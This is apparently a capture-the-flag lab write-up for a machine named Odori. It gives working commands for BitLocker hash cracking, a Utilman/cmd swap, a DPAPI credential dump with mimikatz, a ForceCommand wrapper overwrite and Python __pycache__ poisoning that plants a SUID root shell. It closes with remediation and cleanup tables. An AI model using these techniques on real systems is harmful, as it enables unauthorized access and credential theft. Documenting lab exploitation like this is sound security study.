<img src="Images/Odori%20-%20logo.png" width="240">


# Attack Chain

```
SMB null session → backup share (info.txt)
 └─► BitLocker VMDK + john (<REDACTED>) → volume decrypted
     └─► Utilman.exe ↔ cmd.exe swap → SYSTEM shell (offline)
         └─► DPAPI dump (mimikatz) → svc_backup password
             └─► /opt/restrict writable → SFTP ForceCommand bypass → svc_backup shell
                 └─► __pycache__ poisoning + root cron → root
```

---
# Table of Content

- [Recon](#recon)
	- [Nmap](#nmap)
	- [SMB](#smb)
- [VMDK file](#vmdk-file)
	- [BitLocker](#bitlocker)
	- [Change administrator password](#change-administrator-password)
	- [Script](#script)
	- [DPAPI decrypt](#dpapi-decrypt)
- [SFTP](#sftp)
- [Shell as svc_backup](#shell-as-svc_backup)
- [Privilege Escalation](#privilege-escalation)
	- [Identification](#identification)
	- [Python cache poisoning](#python-cache-poisoning)
	- [Shell as root](#shell-as-root)
- [Summary of findings](#summary-of-findings)
- [Cleanup](#cleanup)

---
We start the challenge with the file `odori.7z` which contained the file `file02.vmdk`.
# Recon

## Nmap

```
nmap -sVC 10.129.*.* -oA scans/odori

PORT    STATE SERVICE     VERSION
22/tcp  open  ssh         OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 336a5a1f35954f4778f45e811bac0eaf (ECDSA)
|_  256 62a0e7ecde218d83cd72cc7bfa9f7f15 (ED25519)
139/tcp open  netbios-ssn Samba smbd 4.6.2
445/tcp open  netbios-ssn Samba smbd 4.6.2
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

2 services, SSH and SMB

## SMB

```
nxc smb 10.129.*.*

SMB         10.129.*.*   445    ODORI            [*] Unix - Samba (name:ODORI) (domain:ODORI) (signing:True) (SMBv1:None) (Null Auth:True)
```

Null auth true


```
nxc smb 10.129.*.* -u '' -p '' --shares
SMB         10.129.*.*   445    ODORI            [*] Unix - Samba (name:ODORI) (domain:ODORI) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.*.*   445    ODORI            [+] ODORI\:
SMB         10.129.*.*   445    ODORI            [*] Enumerated shares
SMB         10.129.*.*   445    ODORI            Share           Permissions            Remark
SMB         10.129.*.*   445    ODORI            -----           -----------            ------
SMB         10.129.*.*   445    ODORI            print$                                 Printer Drivers
SMB         10.129.*.*   445    ODORI            backup          READ                   Server Backups
SMB         10.129.*.*   445    ODORI            IPC$                                   IPC Service (odori server (Samba, Ubuntu))
```

```
smbclientng -u "" --no-pass --host "10.129.*.*"
               _          _ _            _
 ___ _ __ ___ | |__   ___| (_) ___ _ __ | |_      _ __   __ _
/ __| '_ ` _ \| '_ \ / __| | |/ _ \ '_ \| __|____| '_ \ / _` |
\__ \ | | | | | |_) | (__| | |  __/ | | | ||_____| | | | (_| |
|___/_| |_| |_|_.__/ \___|_|_|\___|_| |_|\__|    |_| |_|\__, |
    by @podalirius_                             v3.0.0  |___/

[+] Successfully authenticated to '10.129.*.*' as '.\'!
■[\\10.129.*.*\]> use backup
■[\\10.129.*.*\backup\]> ls
info.txt
■[\\10.129.*.*\backup\]> cat info.txt
Please download the .vmdk file linked in the machine description.
```

We needed to interact with the `.vmdk` given to continue further.

# VMDK file

To exploit this file, we needed to create a Windows Virtual Machine.
## BitLocker

The disk was encrypted with BitLocker.
To extract the password's hash, we used `bitlocker2john`.

```
bitlocker2john -i file02.vmdk > hash.txt
```

And then we attempted to crack it offline.

```
john --wordlist=`fzf-wordlists` hash.txt

<REDACTED>        (?)
```

Typing this password when starting allowed us to decrypt the disk.

## Change administrator password

However we didn't have any password to login as `administrator` or `svc_backup`.

To bypass it, we changed the administrator password by restarting the VM, skipped the decryption, and then Troubleshoot > Advanced options > Command Prompt.

In the command prompt, we unlocked the drive to access its local files.

```
manage-bde -unlock C: -Password

Enter the password to unlock this volume : <REDACTED>
The password successfully unlocked volume C:\
```

We swapped `utilman.exe` with `cmd.exe`.

```
x:\windows\system32> copy C:\Windows\System32\Utilman.exe C:\Windows\Temp\Utilman.exe.bak
x:\windows\system32> copy C:\Windows\System32\cmd.exe C:\Windows\System32\Utilman.exe
```

And when clicking on **Ease of Access**, it opened a shell as **SYSTEM**.

![Odori - cmd](Images/Odori%20-%20cmd.png)

By typing the following command we changed the password for `administrator`.

```
C:\Windows\System32>net user administrator <REDACTED>
```
## Script

At the `C:\` drive root we found the `Script` folder that contained the following.

```
PS C:\Scripts> cat .\backup.ps1

# Odori Backup Script

<#

# Backup via SFTP

# Install and Import Posh-SSH module if not already installed
# Install-Module -Name Posh-SSH -Force -Scope CurrentUser

$SFTPServer = "odori.vl"
$SFTPPort = 22
$SFTPUser = "svc_backup"
$SFTPPassword = "***"
$SFTPRemoteFolder = "/backup"


try {
    $SFTPSession = New-SFTPSession -ComputerName $SFTPServer -Port $SFTPPort -Credential (New-Object PSCredential($SFTPUser, (ConvertTo-SecureString $SFTPPassword -AsPlainText -Force)))
    Write-Host "Starting backup via SFTP..."
    Set-SFTPItem -SessionId $SFTPSession.SessionId -LocalPath "$SourceFolder\*" -RemotePath $SFTPRemoteFolder -Recurse
    Write-Host "Backup via SFTP completed successfully."
    Remove-SFTPSession -SessionId $SFTPSession.SessionId
} catch {
    Write-Host "Error during SFTP backup: $($_.Exception.Message)"
}
#>

# Backup via SMB

$SourceFolder = "C:\data"
$DestinationFolder = "\\odori.vl\backup"

if (-not (Test-Path -Path $DestinationFolder)) {
    New-Item -ItemType Directory -Path $DestinationFolder -Force
}

Write-Host "Starting backup via SMB..."
try {
    Copy-Item -Path $SourceFolder\* -Destination $DestinationFolder -Recurse -Force
    Write-Host "Backup completed successfully."
} catch {
    Write-Host "Error during backup: $($_.Exception.Message)"
}
```

The script had credentials for SFTP, with the password for `svc_backup` hidden, indicating that it was probably encrypted with DPAPI.

There was nothing in  Administrator folders, so we targeted System instead, and discovered one encrypted credentials.

```
PS C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials> ls -Hidden


    Directory: C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials


Mode                 LastWriteTime         Length Name
----                 -------------         ------ ----
-a-hs-         1/11/2025   5:27 AM            560 FB28D44A1080F4C10BF3530DD6D7B9E1
```

## DPAPI decrypt

To decrypt it, we needed the master key, which we could dump with `mimikatz.exe`.

```
.\mimikatz.exe 'privilege::debug' 'token::elevate' 'sekurlsa::dpapi' 'exit'

<SNIP>

Authentication Id : 0 ; 999 (00000000:000003e7)
Session           : UndefinedLogonType from 0
User Name         : FILE02$
Domain            : WORKGROUP
Logon Server      : (null)
Logon Time        : 11/20/2026 11:28:31 AM
SID               : S-1-5-18
         [00000000]
         * GUID      :  {bb3025a7-e7d7-405e-bb83-13113f771deb}
         * Time      :  11/20/2026 12:17:50 PM
         * MasterKey :  <REDACTED>
         * sha1(key) :  <REDACTED>

<SNIP>
```

With the masterkey in our possession, we could finally dump the credential file, and retrieve the `svc_backup`'s password.

```
.\mimikatz.exe 'token::elevate' 'privilege::debug' 'dpapi::cred /masterkey:<REDACTED> /in:C:\Windows\System32\config\systemprofile\AppData\Local\Microsoft\Credentials\FB28D44A1080F4C10BF3530DD6D7B9E1' 'exit'

<SNIP>

UserName       : FILE02\svc_backup
CredentialBlob : <REDACTED>

<SNIP>
```

# SFTP

```
nxc ssh 10.129.*.* -u 'svc_backup' -p '<REDACTED>'
SSH         10.129.*.*   22     10.129.*.*    [*] SSH-2.0-OpenSSH_8.9p1 Ubuntu-3ubuntu0.15
SSH         10.129.*.*   22     10.129.*.*    [+] svc_backup:<REDACTED>  Network Devices

ssh svc_backup@10.129.*.*

svc_backup@10.129.*.*'s password:<REDACTED>
```

Even with our password accepted, we couldn't connect over SSH, and we remembered that the script was mentioning SFTP which also runs on port 22 like SSH.

```
sftp svc_backup@10.129.*.*
svc_backup@10.129.*.*'s password:<REDACTED>
Connected to 10.129.*.*.
sftp>
```

We were connected, and we could grab the user flag from there since we were in `svc_backup` home directory.

```
sftp> get user.txt
Fetching /home/svc_backup/user.txt to user.txt
user.txt  
```

# Shell as svc_backup

To gain a shell over SSH, we first enumerated the accessible files.

```
sftp> ls -la
drwxr-x---    5 svc_backup svc_backup     4096 Apr  6  2026 .
drwxr-xr-x    4 root     root         4096 Jan 11  2025 ..
lrwxrwxrwx    1 root     root            9 Apr  6  2026 .bash_history
-rw-r--r--    1 svc_backup svc_backup      220 Jan 11  2025 .bash_logout
-rw-r--r--    1 svc_backup svc_backup     3771 Jan 11  2025 .bashrc
drwx------    2 svc_backup svc_backup     4096 Jan 11  2025 .cache
drwxrwxr-x    3 svc_backup svc_backup     4096 Jan 15  2025 .local
-rw-r--r--    1 svc_backup svc_backup      807 Jan 11  2025 .profile
drwxr-xr-x    2 svc_backup svc_backup     4096 Jan 11  2025 .ssh
-rw-r-----    1 root     svc_backup       33 Nov 20 19:44 user.txt
```

We were in `svc_backup`'s home directory. We tried to inject our own ssh key but we still couldn't login with it.

We inspected the `sshd_config` under `/etc/ssh` and discovered that a custom command would run when `svc_backup` connected over SSH.

```
sftp> get /etc/ssh/sshd_config

cat sshd_config

<SNIP>

Match group svc_backup
        #ChrootDirectory /backup
        ForceCommand /opt/restrict /home/%u
        AllowTcpForwarding no
```

The file contained the following :

```
sftp> get /opt/restrict

cat restrict
#!/bin/bash

/usr/lib/openssh/sftp-server -d $1
```

This constrained the login over SFTP which we didn't want. However, we had the possibility to edit the file.

```
sftp> ls -la
<SNIP>
-rwxrwxr-x    1 svc_backup root           48 Jan 11  2025 restrict
```

This meant we could upload our own script which would bypass the restriction.

```
cat restrict
#!/bin/bash

#/usr/lib/openssh/sftp-server -d $1
/bin/bash
```

```
sftp> put restrict
Uploading restrict to /opt/restrict
```

And we could login over SSH.

```
ssh svc_backup@10.129.*.*
svc_backup@10.129.*.*'s password:

svc_backup@odori:~$
```

# Privilege Escalation

## Identification

Common privilege escalation vectors didn't work and our user didn't have sudo privileges. But we noticed that there were 2 uncommon folders at `/`.

```
svc_backup@odori:/$ ls

archive  backup  bin  boot  dev  etc  home  lib  lib32  lib64  libx32  lost+found  media  mnt  opt  proc  root  run  sbin  snap  srv  sys  tmp  usr  var
```

We had write permission over the folder `backup`, which was linked to the SMB share we saw earlier.

```
svc_backup@odori:/$ ls -la backup/
total 12
drwxrwxr-x  2 svc_backup root 4096 Jun 25  2025 .
drwxr-xr-x 21 root       root 4096 Apr 24  2026 ..
-rw-r--r--  1 root       root   66 Jun 25  2025 info.txt
```

We also looked inside `/opt/archiver`, and discovered some python scripts.

```
svc_backup@odori:/opt/archiver$ ls -la
total 20
drwxr-xr-x 3 root root 4096 Apr 24  2026 .
drwxr-xr-x 3 root root 4096 Apr 24  2026 ..
-rw-r--r-- 1 root root  812 Jan 11  2025 app.py
-rw-r--r-- 1 root root  412 Jan 16  2025 helper.py
drwxr-xrwx 2 root root 4096 Apr 24  2026 __pycache__
```

The `__pycache__` folder was writable by our user, and looking at privilege escalation vector using the python cache led us to [this](https://dollarboysushil.com/posts/python-pycache-poisoning-privilege-escalation/) article.

To exploit this, we needed to find a script that would be run as another user, so we uploaded `pspy` to the target to see if there was a cronjob, and we identified a scheduled task that would run every minute as `root` (UID=0) and executed the script `/opt/archiver/app.py`.

```
chmod +x pspy64
./pspy64

<SNIP>

2026/11/20 22:14:01 CMD: UID=0     PID=3314   | /usr/sbin/CRON -f -P
2026/11/20 22:14:01 CMD: UID=0     PID=3316   | python3 /opt/archiver/app.py
2026/11/20 22:14:01 CMD: UID=0     PID=3315   | /bin/sh -c python3 /opt/archiver/app.py
2026/11/20 22:15:02 CMD: UID=0     PID=3318   | /usr/sbin/CRON -f -P
2026/11/20 22:15:02 CMD: UID=0     PID=3320   | python3 /opt/archiver/app.py
2026/11/20 22:15:02 CMD: UID=0     PID=3319   | /bin/sh -c python3 /opt/archiver/app.py

<SNIP>
```

We examined the script.

```
svc_backup@odori:/$ cat /opt/archiver/app.py

import os
from datetime import datetime, timedelta
from helper import tar_and_move_files

backup_dir = '/backup'
archive_dir = '/archive'
threshold_date = datetime.now() - timedelta(days=3*365)

def scan_and_archive_files():
    if not os.path.exists(archive_dir):
        os.makedirs(archive_dir)
    for root, dirs, files in os.walk(backup_dir):
        for file in files:
            file_path = os.path.join(root, file)
            file_mod_time = datetime.fromtimestamp(os.path.getmtime(file_path))
            if file_mod_time < threshold_date:
                print(f'Moving {file_path} to archive...')
                tar_and_move_files(file_path, archive_dir)
            else:
                print(f'{file_path} is not old enough to archive.')

if __name__ == '__main__':
    scan_and_archive_files()
```

The script defined the 2 uncommon folder under `/`, and looked for files in `backup` older than 3 years, to move them into `archive`. The script imported helper functions from a local module (`helper.py`) in the same directory.

```
svc_backup@odori:/opt/archiver$ cat helper.py
import os
import subprocess
from datetime import datetime

def tar_and_move_files(file_path, archive_dir):
    current_date = datetime.now().strftime('%Y-%m-%d')
    tar_filename = os.path.join(archive_dir, f'{current_date}_{os.path.basename(file_path)}.tar.gz')
    subprocess.Popen(["/usr/bin/tar", "-czf", tar_filename, "-C", os.path.dirname(file_path), os.path.basename(file_path)])
    os.remove(file_path)
```

`helper.py` did the actual work (tar + `os.remove`) and was **called each time** `app.py` found a file old enough to archive, so we needed an old file to trigger it.

We then inspected the content of  `__pycache__`.

```
svc_backup@odori:/opt/archiver/__pycache__$ ls
helper.cpython-310.pyc
```

The file was the compiled bytecode of `helper.py`, cached by Python in this directory.
## Python cache poisoning

With all these information, we could start our poisoning attack by first creating a malicious `helper.py` that would copy `/bin/bash` to `/tmp` and add the SUID bit.

```
svc_backup@odori:/opt/archiver/__pycache__$ cat helper.py
import os

os.system("cp /bin/bash /tmp/evil && chmod 4755 /tmp/evil")
```

Then we needed to compile the python source file into bytecode (`.pyc`) so it could be trusted by python during execution.

```
svc_backup@odori:/opt/archiver/__pycache__$ cat compile.py
import py_compile
from py_compile import PycInvalidationMode

py_compile.compile(
        "helper.py",
        cfile="helper.cpython-310.pyc",
        invalidation_mode=PycInvalidationMode.UNCHECKED_HASH
)

print ("[+] pyc generated successfully")
```

```
svc_backup@odori:/opt/archiver/__pycache__$ python3 compile.py
[+] pyc generated successfully
```

For the script to be executed, we needed to add a file in the backup folder with a very old timestamp, which would trigger `app.py` and use our malicious python cache file to escalate our privileges.

```
svc_backup@odori:/opt/archiver/__pycache__$ touch -d '2020-01-01 12:00:00.000000000 +0000' /backup/hacked
```

After a minute, we saw our SUID bash inside `/tmp`.

```
svc_backup@odori:/opt/archiver/__pycache__$ ls /tmp
evil
```

## Shell as root

```
svc_backup@odori:/opt/archiver$ /tmp/evil -p
evil-5.1# id
uid=1001(svc_backup) gid=1001(svc_backup) euid=0(root) groups=1001(svc_backup)
```

And we could get the root flag.

> [!TIP]
> **Machine rooted**

---
# Summary of findings

|#|Weakness|Impact|Remediation|
|---|---|---|---|
|1|SMB null authentication on the `backup` share|Unauthenticated enumeration and file read|Disable null/guest access (`restrict anonymous`, `map to guest = never`), require authentication|
|2|Raw VMDK backup image reachable|Full offline access to the OS disk, bypassing runtime controls|Never expose raw disk images; encrypt backups with keys stored separately|
|3|Weak BitLocker passphrase (`<REDACTED>`)|Volume decrypted by offline brute-force in seconds|Enforce a strong passphrase + TPM protector|
|4|Offline tampering → Utilman/cmd swap|SYSTEM shell with no credential|Pre-boot auth (TPM+PIN), Secure Boot, disable WinRE prompt|
|5|Credentials in backup script + DPAPI blob|Recovery of `svc_backup` password|Keep secrets out of scripts; use a secrets manager / gMSA; rotate exposed creds|
|6|SYSTEM DPAPI masterkey recoverable from disk|Decryption of any SYSTEM-stored credential|Follows from #2/#4 — deny offline disk access|
|7|`ForceCommand` wrapper `/opt/restrict` writable by `svc_backup`|SFTP restriction bypass → interactive shell|Wrapper `root:root`, mode `755`, not writable by the constrained user|
|8|World-writable `__pycache__` + root cron importing `helper`|Bytecode-cache poisoning → code execution as root|`__pycache__` owned by root and not world-writable; run the job as a low-priv account|
|9|`/backup` writable by `svc_backup`, consumed by a root process|Attacker-controlled input drives the privileged job|Keep the root job away from user-writable paths|

# Cleanup

| Artifact / change                             | Location                                                                      | Action                                                       |
| --------------------------------------------- | ----------------------------------------------------------------------------- | ------------------------------------------------------------ |
| Replaced wrapper                              | `/opt/restrict`                                                               | Restore the original (`/usr/lib/openssh/sftp-server -d $1`)  |
| Injected SSH key                              | `/home/svc_backup/.ssh/authorized_keys`                                       | Remove the added key                                         |
| Malicious module + bytecode                   | `/opt/archiver/__pycache__/helper.py`, `helper.cpython-310.pyc`, `compile.py` | Delete them, restore the legitimate `helper.cpython-310.pyc` |
| Trigger file                                  | `/backup/hacked` (archived to `/archive/*.tar.gz`)                            | Remove the file and the resulting archive in `/archive`      |
| SUID bash                                     | `/tmp/evil`                                                                   | `rm -f /tmp/evil`                                            |
| Enumeration tool                              | `pspy64`                                                                      | Remove the uploaded binary                                   |

<div align="center">
  <img src="Images/Odori%20-%20pwned.png" width="600" alt="Odori has been Pwned">
</div>
